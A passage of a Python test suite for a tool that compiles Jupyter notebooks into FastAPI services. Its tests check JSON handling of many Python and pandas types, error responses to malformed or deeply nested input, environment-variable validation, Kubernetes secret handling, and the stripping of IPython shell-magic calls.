from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name):
    response = client.post("/" + name, json={{"n": 1}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

assert call("month") == "2024-01"
assert call("months") == ["2024-01", "2024-02"]
assert call("interval") == {{"left": 0, "right": 1.5, "closed": "right"}}
assert call("bins") == [
    {{"left": 0, "right": 2, "closed": "right"}},
    {{"left": 2, "right": 6, "closed": "right"}},
]
assert call("counts") == {{"2024-01-01T00:00:00": 1, "2024-01-02T00:00:00": 2}}
assert call("by_month") == {{"2024-01": 3}}
print("PANDAS_SCALARS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "PANDAS_SCALARS_E2E_OK" in proc.stdout


def test_compiler_pipeline_bytes_and_binary_file_parameters_accept_data_uris(tmp_path):
    """Confirmed before this: a `bytes` parameter received the UTF-8 bytes of
    the data URI string itself (so the app's own binary output could not be
    sent back in), and an io.BytesIO parameter got a bare str -- a 500."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import io\nfrom typing import BinaryIO, Optional\n"
                    "def make_png(n: int):\n    return b'\\x89PNG\\r\\n\\x1a\\n' + bytes([n])\n\n"
                    "def inspect_blob(blob: bytes):\n    return blob.hex()\n\n"
                    "def read_file(f: io.BytesIO):\n    return f.read().hex()\n\n"
                    "def read_binary(f: BinaryIO):\n    return len(f.read())\n\n"
                    "def maybe_blob(blob: Optional[bytes] = None):\n    return None if blob is None else len(blob)\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def post(name, body):
    return client.post("/" + name, json=body, headers=headers)

def result(name, body):
    r = post(name, body)
    assert r.status_code == 200, (name, r.text)
    return r.json()["result"]

png_uri = result("make_png", {{"n": 7}})
assert png_uri.startswith("data:image/png;base64,")
# The app's own binary output round-trips back in as the original bytes.
assert result("inspect_blob", {{"blob": png_uri}}) == "89504e470d0a1a0a07"
assert result("read_file", {{"f": png_uri}}) == "89504e470d0a1a0a07"
assert result("read_binary", {{"f": "YWJj"}}) == 3  # base64 of b"abc"
assert result("inspect_blob", {{"blob": "aGk="}}) == "6869"  # base64 of b"hi"
assert post("inspect_blob", {{"blob": "hi there"}}).status_code == 422  # text is not silently reinterpreted
assert result("maybe_blob", {{}}) is None
assert result("maybe_blob", {{"blob": "data:application/octet-stream;base64,AAE="}}) == 2
bad = post("inspect_blob", {{"blob": "data:image/png;base64,***"}})
assert bad.status_code == 422 and "base64" in bad.text, bad.text
assert post("inspect_blob", {{}}).status_code == 422
print("BINARY_PARAMS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "BINARY_PARAMS_E2E_OK" in proc.stdout


def test_compiler_pipeline_unmodeled_parameter_types_are_rebuilt_from_json(tmp_path):
    """Confirmed before this: a parameter typed as a plain notebook class
    (or numpy scalar / pandas Timestamp) degraded to Any and reached the
    function as a raw dict/str, so `cfg.lr` / `ts.year` was a 500."""
    pytest.importorskip("numpy")
    pytest.importorskip("pandas")
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import numpy as np\nimport pandas as pd\nfrom typing import Optional\n"
                    "class Settings:\n    def __init__(self, lr: float, epochs: int = 3):\n"
                    "        self.lr = lr\n        self.epochs = epochs\n\n"
                    "class Point:\n    def __init__(self, x, y):\n        self.x, self.y = x, y\n\n"
                    "class Bag:\n    pass\n\n"
                    "def bag(b: Bag):\n    return b.k\n\n"
                    "def plan(cfg: Settings):\n    return cfg.lr * cfg.epochs\n\n"
                    "def norm(p: Point):\n    return p.x ** 2 + p.y ** 2\n\n"
                    "def maybe(cfg: Optional[Settings] = None):\n    return None if cfg is None else cfg.epochs\n\n"
                    "def year(ts: pd.Timestamp):\n    return ts.year\n\n"
                    "def scaled(x: np.float64):\n    return float(x.round(1))\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def post(name, body):
    return client.post("/" + name, json=body, headers=headers)

def result(name, body):
    r = post(name, body)
    assert r.status_code == 200, (name, r.text)
    return r.json()["result"]

assert result("plan", {{"cfg": {{"lr": 0.5}}}}) == 1.5  # object -> keyword args
assert result("norm", {{"p": [3, 4]}}) == 25  # array -> positional args
assert result("bag", {{"b": {{"k": 2}}}}) == 2  # no __init__ -> attributes
assert result("maybe", {{"cfg": {{"lr": 1, "epochs": 7}}}}) == 7
assert result("maybe", {{}}) is None
assert result("year", {{"ts": "2024-03-05"}}) == 2024  # scalar -> single arg
assert result("scaled", {{"x": 1.26}}) == 1.3
bad = post("plan", {{"cfg": {{"wrong": 1}}}})
assert bad.status_code == 422 and "Settings" in bad.text, bad.text
print("UNMODELED_PARAMS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "UNMODELED_PARAMS_E2E_OK" in proc.stdout


def test_compiler_pipeline_dataframe_index_labels_are_kept_in_records(tmp_path):
    """Confirmed before this: a returned groupby/agg or set_index DataFrame
    lost its index -- the group keys -- because records drop the index."""
    pytest.importorskip("pandas")
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import pandas as pd\n"
                    "df = pd.DataFrame({'team': ['a', 'a', 'b'], 'year': [1, 2, 1], 'pts': [1, 2, 3]})\n\n"
                    "def by_team(n: int):\n    return df.groupby('team').agg(total=('pts', 'sum'))\n\n"
                    "def by_two(n: int):\n    return df.groupby(['team', 'year'])[['pts']].sum()\n\n"
                    "def labelled(n: int):\n    return pd.DataFrame({'v': [1]}, index=['x'])\n\n"
                    "def filtered(n: int):\n    return df[df.pts > 1]\n\n"
                    "def clash(n: int):\n    return df.set_index('team', drop=False)[['team']]\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name):
    response = client.post("/" + name, json={{"n": 1}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

assert call("by_team") == [{{"team": "a", "total": 3}}, {{"team": "b", "total": 3}}]
assert call("by_two") == [
    {{"team": "a", "year": 1, "pts": 1}},
    {{"team": "a", "year": 2, "pts": 2}},
    {{"team": "b", "year": 1, "pts": 3}},
]
assert call("labelled") == [{{"index": "x", "v": 1}}]
# An unnamed integer index (a fresh or filtered frame) is still dropped.
assert call("filtered") == [{{"team": "a", "year": 2, "pts": 2}}, {{"team": "b", "year": 1, "pts": 3}}]
assert call("clash") == [{{"team": "a"}}, {{"team": "a"}}, {{"team": "b"}}]
print("FRAME_INDEX_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "FRAME_INDEX_E2E_OK" in proc.stdout


def test_compiler_pipeline_containers_of_unmodeled_types_rebuild_each_item(tmp_path):
    """Confirmed before this: List[Settings], Dict[str, pd.Timestamp] and
    Optional[List[...]] parameters degraded to Any as a whole, so every item
    reached the function as raw JSON -- a 500 on `c.lr` / `ts.year`."""
    pytest.importorskip("pandas")
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import pandas as pd\nfrom typing import Dict, List, Optional, Tuple\n"
                    "class Settings:\n    def __init__(self, lr: float):\n        self.lr = lr\n\n"
                    "def rates(cfgs: List[Settings]):\n    return [c.lr for c in cfgs]\n\n"
                    "def years(d: Dict[str, pd.Timestamp]):\n    return {k: v.year for k, v in d.items()}\n\n"
                    "def maybe(c: Optional[List[Settings]] = None):\n    return None if c is None else sum(x.lr for x in c)\n\n"
                    "def nested(groups: Dict[str, List[Settings]]):\n    return {k: [c.lr for c in v] for k, v in groups.items()}\n\n"
                    "def pair(p: Tuple[Settings, int]):\n    return p[0].lr * p[1]\n\n"
                    "def unique(s: set[pd.Timestamp]):\n    return sorted(t.month for t in s)\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def post(name, body):
    return client.post("/" + name, json=body, headers=headers)

def result(name, body):
    r = post(name, body)
    assert r.status_code == 200, (name, r.text)
    return r.json()["result"]

assert result("rates", {{"cfgs": [{{"lr": 0.1}}, {{"lr": 0.2}}]}}) == [0.1, 0.2]
assert result("years", {{"d": {{"a": "2024-01-05", "b": "2021-06-01"}}}}) == {{"a": 2024, "b": 2021}}
assert result("maybe", {{"c": [{{"lr": 1}}, {{"lr": 2}}]}}) == 3
assert result("maybe", {{}}) is None
assert result("nested", {{"groups": {{"g": [{{"lr": 5}}]}}}}) == {{"g": [5]}}
assert result("pair", {{"p": [{{"lr": 2}}, 3]}}) == 6
assert result("unique", {{"s": ["2024-03-01", "2024-01-01"]}}) == [1, 3]
bad = post("rates", {{"cfgs": [{{"nope": 1}}]}})
assert bad.status_code == 422 and "Settings" in bad.text, bad.text
print("UNMODELED_CONTAINERS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "UNMODELED_CONTAINERS_E2E_OK" in proc.stdout


def test_compiler_pipeline_named_tuples_are_returned_as_objects_keyed_by_field(tmp_path):
    """Confirmed before this: a returned namedtuple / NamedTuple came back as
    a bare list, losing every field name; plain tuples are unchanged."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import collections\nfrom typing import NamedTuple\n"
                    "Pair = collections.namedtuple('Pair', 'left right')\n"
                    "class Stats(NamedTuple):\n    mean: float\n    std: float\n    tags: tuple\n\n"
                    "def summary(n: int):\n    return Stats(float('nan'), 1.5, ('a', b'\\xff'))\n\n"
                    "def pairs(n: int):\n    return [Pair(i, i * 2) for i in range(n)]\n\n"
                    "def plain(n: int):\n    return (1, 2)\n\n"
                    "def echo(s: Stats):\n    return s.std\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name, body=None):
    response = client.post("/" + name, json=body or {{"n": 2}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

stats = call("summary")
assert stats == {{"mean": None, "std": 1.5, "tags": ["a", "data:application/octet-stream;base64,/w=="]}}, stats
assert call("pairs") == [{{"left": 0, "right": 0}}, {{"left": 1, "right": 2}}]
assert call("plain") == [1, 2]
# The object form feeds straight back into a NamedTuple parameter.
assert call("echo", {{"s": {{"mean": 0, "std": 2.5, "tags": []}}}}) == 2.5
print("NAMEDTUPLE_JSON_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "NAMEDTUPLE_JSON_E2E_OK" in proc.stdout


def test_compiler_pipeline_strings_with_lone_surrogates_are_returned_as_json_not_a_bare_500(tmp_path):
    """Confirmed before this: a returned str holding a lone surrogate (a
    non-UTF-8 filename from os.listdir, bytes decoded with surrogateescape)
    crashed the response encoder after the endpoint's error handling -- a
    plain-text "Internal Server Error" instead of the app's JSON."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "def name(n: int) -> str:\n    return b'caf\\xe9.txt'.decode('utf-8', 'surrogateescape')\n\n"
                    "def names(n: int):\n    return {'a\\ud800': ['ok', 'x\\udfffy']}\n\n"
                    "def clean(n: int) -> str:\n    return 'caf\\u00e9'\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name):
    response = client.post("/" + name, json={{"n": 1}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

assert call("name") == "caf\\ufffd.txt"
assert call("names") == {{"a\\ufffd": ["ok", "x\\ufffdy"]}}
assert call("clean") == "caf\\u00e9"
print("SURROGATE_JSON_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "SURROGATE_JSON_E2E_OK" in proc.stdout


def test_openapi_declares_the_result_envelope_as_the_success_response_schema(tmp_path):
    """Confirmed before this: every notebook endpoint's 200 response had the
    schema `{}` (any value) although every success body is {"result": ...},
    so generic OpenAPI tooling saw an untyped response."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    _write_notebook_importing(notebook_path, "def add(a: int, b: int) -> int:\n    return a + b\n")

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

content = app.openapi()["paths"]["/add"]["post"]["responses"]["200"]["content"]["application/json"]
assert content["schema"] == {{
    "type": "object", "properties": {{"result": {{"type": "integer"}}}}, "required": ["result"],
}}, content
assert content["example"] == {{"result": 0}}, content

client = TestClient(app, raise_server_exceptions=False)
response = client.post("/add", json={{"a": 1, "b": 2}}, headers={{"X-API-Key": "notebook-to-api-dev-key"}})
assert response.status_code == 200 and response.json() == {{"result": 3}}, response.text
print("OPENAPI_ENVELOPE_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "OPENAPI_ENVELOPE_E2E_OK" in proc.stdout


def test_generated_app_names_the_environment_variable_with_a_malformed_number(tmp_path):
    """Confirmed before this: NOTEBOOK_API_MAX_REQUEST_BYTES=10MB (or a blank
    value from a compose file) crashed the import with a bare "invalid literal
    for int()" that never named the variable; blank now means the default."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    _write_notebook_importing(notebook_path, "def add(a: int, b: int) -> int:\n    return a + b\n")

    script = f"""
import os, sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

import importlib

for name, value, ok in (
    ("NOTEBOOK_API_MAX_REQUEST_BYTES", "10MB", False),
    ("NOTEBOOK_API_RATE_LIMIT_PER_MINUTE", "1.5", False),
    ("NOTEBOOK_API_WEBHOOK_RETRY_BACKOFF_SECONDS", "soon", False),
    ("NOTEBOOK_API_TASK_TTL_SECONDS", "  ", True),
    ("NOTEBOOK_API_WEBHOOK_RETRY_BACKOFF_SECONDS", "0.25", True),
):
    os.environ[name] = value
    for module in [m for m in sys.modules if m == "generated" or m.startswith("generated.")]:
        del sys.modules[module]
    try:
        app_module = importlib.import_module("generated.app")
        assert ok, (name, value, "should have been rejected")
    except RuntimeError as exc:
        assert not ok and name in str(exc) and repr(value) in str(exc), (name, str(exc))
    del os.environ[name]
print("ENV_NUMBER_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=120,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ENV_NUMBER_E2E_OK" in proc.stdout


def test_deeply_nested_invalid_request_body_gets_a_json_422_not_a_plain_text_500(tmp_path):
    """Confirmed before this: FastAPI's 422 handler recursed through the
    echoed `input` of a 5000-level nested body, raised RecursionError, and the
    client got a plain-text "Internal Server Error" instead of the app's JSON."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    _write_notebook_importing(
        notebook_path, "def pick(label: str = 'a', count: int = 1) -> int:\n    return count\n"
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key", "Content-Type": "application/json"}}

# The handler itself, fed an error whose echoed input is 5000 levels deep
# (what made jsonable_encoder raise RecursionError), on any Python version.
import asyncio
import json
from fastapi.exceptions import RequestValidationError

nested = []
for _ in range(5000):
    nested = [nested]
exc = RequestValidationError(
    [{{"type": "string_type", "loc": ("body", "label"), "msg": "Input should be a valid string", "input": nested}}]
)
handler = app.exception_handlers[RequestValidationError]
direct = asyncio.run(handler(None, exc))
assert direct.status_code == 422, direct.status_code
assert direct.headers["content-type"].startswith("application/json")
assert json.loads(direct.body)["detail"][0]["loc"] == ["body"], direct.body

# Over HTTP: where the body still parses (Python 3.12+) the handler answers
# 422; older versions' JSON parser refuses a body this deep first and
# FastAPI answers 400. Either is a JSON error, never a plain-text 500.
deep = b'{{"label": ' + b"[" * 5000 + b"]" * 5000 + b"}}"
response = client.post("/pick", content=deep, headers=headers)
assert response.status_code in (400, 422), (response.status_code, response.text[:200])
assert response.headers["content-type"].startswith("application/json")
assert "detail" in response.json(), response.text
if response.status_code == 422:
    assert response.json()["detail"][0]["loc"] == ["body"], response.text

# Ordinary validation errors keep FastAPI's usual shape.
response = client.post("/pick", json={{"count": "many"}}, headers=headers)
assert response.status_code == 422
error = response.json()["detail"][0]
assert error["type"] == "int_parsing" and error["loc"] == ["body", "count"], error
print("DEEP_BODY_422_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=120,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "DEEP_BODY_422_E2E_OK" in proc.stdout


def test_compiler_pipeline_stdlib_mappings_sequences_exceptions_and_matches_are_plain_json(tmp_path):
    """Confirmed before this: ChainMap/UserDict came back as {"maps": ...} /
    {"data": ...}, a UserList as {"data": [...]}, a returned exception as a
    silent {}, and a re.Match or slice was a 500."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                "source": (
                    "import collections, re, types\n"
                    "def chained(n: int):\n    return collections.ChainMap({'a': 1}, {'a': 9, 'b': float('nan')})\n\n"
                    "def user_dict(n: int):\n    return collections.UserDict({'k': [1]})\n\n"
                    "def user_list(n: int):\n    return collections.UserList([float('inf'), 2])\n\n"
                    "def frozen(n: int):\n    return types.MappingProxyType({'x': b'\\xff'})\n\n"
                    "def failure(n: int):\n    return ValueError('bad input')\n\n"
                    "def matched(n: int):\n    return re.match(r'(?P<num>\\d+)(x)', '42x!')\n\n"
                    "def no_match(n: int):\n    return re.match(r'\\d', 'abc')\n\n"
                    "def window(n: int):\n    return slice(1, n)\n\n"
                    "def text(n: int):\n    return 'abc'\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name):
    response = client.post("/" + name, json={{"n": 5}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

assert call("chained") == {{"a": 1, "b": None}}  # first map wins, as ChainMap lookups do
assert call("user_dict") == {{"k": [1]}}
assert call("user_list") == [None, 2]
assert call("frozen") == {{"x": "data:application/octet-stream;base64,/w=="}}
assert call("failure") == {{"error": "ValueError", "message": "bad input"}}
assert call("matched") == {{"match": "42x", "groups": ["42", "x"], "named": {{"num": "42"}}, "span": [0, 3]}}
assert call("no_match") is None
assert call("window") == {{"start": 1, "stop": 5, "step": None}}
assert call("text") == "abc"  # strings are not treated as sequences
print("STDLIB_JSON_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "STDLIB_JSON_E2E_OK" in proc.stdout


def test_kubernetes_manifest_reads_the_api_key_from_a_secret_and_requires_a_custom_key():
    """Confirmed before this: the manifest shipped NOTEBOOK_API_KEY as a plain
    literal set to the app's public default, so a cluster deployment applied
    as generated was callable by anyone who knew this project's source."""
    yaml = pytest.importorskip("yaml")

    from backend.generator.api_generator import GENERATED_APP_ENV_VARS
    from backend.generator.kubernetes_generator import kubernetes_manifest_content

    manifest = kubernetes_manifest_content("My_App", GENERATED_APP_ENV_VARS)
    deployment = next(yaml.safe_load_all(manifest))
    env = {e["name"]: e for e in deployment["spec"]["template"]["spec"]["containers"][0]["env"]}

    assert env["NOTEBOOK_API_KEY"] == {
        "name": "NOTEBOOK_API_KEY",
        "valueFrom": {"secretKeyRef": {"name": "my-app-secrets", "key": "NOTEBOOK_API_KEY"}},
    }
    # The app refuses to start on the default key, so a missing/default
    # Secret can't silently open the deployment.
    assert env["NOTEBOOK_API_REQUIRE_CUSTOM_KEY"]["value"] == "true"
    # Everything else is still a plain value with the app's own default.
    assert env["PORT"]["value"] == "8000"
    assert env["NOTEBOOK_API_STRICT_FIELDS"]["value"] == "false"
    assert "notebook-to-api-dev-key" not in manifest
    # The header tells the operator how to create the Secret, with the same name.
    assert "kubectl create secret generic my-app-secrets" in manifest.splitlines()[1]


def test_kubernetes_manifest_without_env_vars_has_no_secret_reference():
    from backend.generator.kubernetes_generator import kubernetes_manifest_content

    manifest = kubernetes_manifest_content("generated", [])
    assert "secretKeyRef" not in manifest
    assert "name: PORT" in manifest


def test_neutralize_ipython_shell_calls_replaces_unguarded_magic_calls_keeping_lines():
    from backend.compiler import _neutralize_ipython_shell_calls

    code = (
        "get_ipython().run_line_magic('matplotlib', 'inline')\n"
        "out = get_ipython().system('echo é')\n"
        "get_ipython().run_cell_magic(\n    'time',\n    '',\n    'x = 1')\n"
        "y = 2\n"
        "get_ipython().run_line_magic('a', get_ipython().system('b'))\n"
    )
    result = _neutralize_ipython_shell_calls(code)

    assert "get_ipython" not in result
    assert result.count("\n") == code.count("\n")
    namespace = {}
    exec(result, namespace)
    assert namespace["out"] is None and namespace["y"] == 2


def test_neutralize_ipython_shell_calls_leaves_other_code_alone():
    from backend.compiler import _neutralize_ipython_shell_calls

    guarded = "if get_ipython() is not None:\n    pass\nget_ipython().kernel\n"
    assert _neutralize_ipython_shell_calls(guarded) == guarded
    assert _neutralize_ipython_shell_calls("def broken(:\n") == "def broken(:\n"
    assert _neutralize_ipython_shell_calls("shell.run_line_magic('x', 'y')\n") == "shell.run_line_magic('x', 'y')\n"


def test_with_jupyter_prelude_neutralizes_magic_calls_unless_notebook_defines_get_ipython():
    from backend.compiler import _with_jupyter_prelude

    stubbed = _with_jupyter_prelude("get_ipython().run_line_magic('matplotlib', 'inline')\nx = 1\n")
    namespace = {}
    exec(stubbed, namespace)
    assert namespace["x"] == 1

    own = "def get_ipython():\n    return 1\nget_ipython().run_line_magic('a', 'b')\n"
    assert _with_jupyter_prelude(own) == own


def _write_notebook_importing(path, source):
    import nbformat

    notebook = nbformat.v4.new_notebook()
    notebook.cells = [nbformat.v4.new_code_cell(source)]
    with open(path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)


def test_literal_dynamic_imports_reach_requirements_txt(tmp_path):
    """`importlib.import_module("plotly.express")` and `__import__("seaborn")`
    import a third-party package as surely as an import statement does, but
    only statements reached requirements.txt -- the generated app then died
    with ModuleNotFoundError. Relative, non-literal and stdlib names add none."""
    from backend.compiler import compile_notebook, extract_third_party_imports

    source = (
        "import importlib\n"
        "def draw(kind: str) -> str:\n"
        "    px = importlib.import_module('plotly_dyn_pkg.express')\n"
        "    sns = __import__('seaborn_dyn_pkg')\n"
        "    importlib.import_module('.sibling', package='x')\n"
        "    importlib.import_module(kind)\n"
        "    importlib.import_module('json.decoder')\n"
        "    return 'ok'\n"
    )
    assert sorted(extract_third_party_imports([source])) == ["plotly_dyn_pkg", "seaborn_dyn_pkg"]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(notebook, source)
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))
    requirements = (out / "requirements.txt").read_text()
    assert "plotly_dyn_pkg" in requirements and "seaborn_dyn_pkg" in requirements
    assert "sibling" not in requirements and "json" not in requirements


def test_find_local_modules_matches_sibling_modules_and_packages_only(tmp_path):
    from backend.compiler import find_local_modules

    (tmp_path / "helpers.py").write_text("X = 1\n")
    (tmp_path / "pkg").mkdir()
    (tmp_path / "pkg" / "__init__.py").write_text("")
    (tmp_path / "plain_dir").mkdir()
    notebook = tmp_path / "nb.ipynb"

    found = find_local_modules(notebook, {"helpers", "pkg", "plain_dir", "numpy", "not an id"})

    assert found == {"helpers": tmp_path / "helpers.py", "pkg": tmp_path / "pkg"}
    assert find_local_modules(None, {"helpers"}) == {}


def test_compile_ships_local_modules_and_keeps_them_out_of_requirements(tmp_path):
    from backend.compiler import compile_notebook

    (tmp_path / "helpers.py").write_text("def twice(x):\n    return x * 2\n")
    (tmp_path / "pkg").mkdir()
    (tmp_path / "pkg" / "__init__.py").write_text("VALUE = 3\n")
    (tmp_path / "pkg" / "__pycache__").mkdir()
    (tmp_path / "pkg" / "__pycache__" / "x.pyc").write_bytes(b"")
    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import helpers\nfrom pkg import VALUE\n\n"
        "def run(a: int) -> int:\n    return helpers.twice(a) + VALUE\n",
    )
    out = tmp_path / "out"

    compile_notebook(str(notebook), str(out))

    requirements = (out / "requirements.txt").read_text()
    assert "helpers" not in requirements and "pkg" not in requirements
    assert (out / "runtime" / "helpers.py").read_text().startswith("def twice")
    assert (out / "runtime" / "pkg" / "__init__.py").exists()
    assert not (out / "runtime" / "pkg" / "__pycache__").exists()

    module_source = (out / "runtime" / "notebook_module.py").read_text()
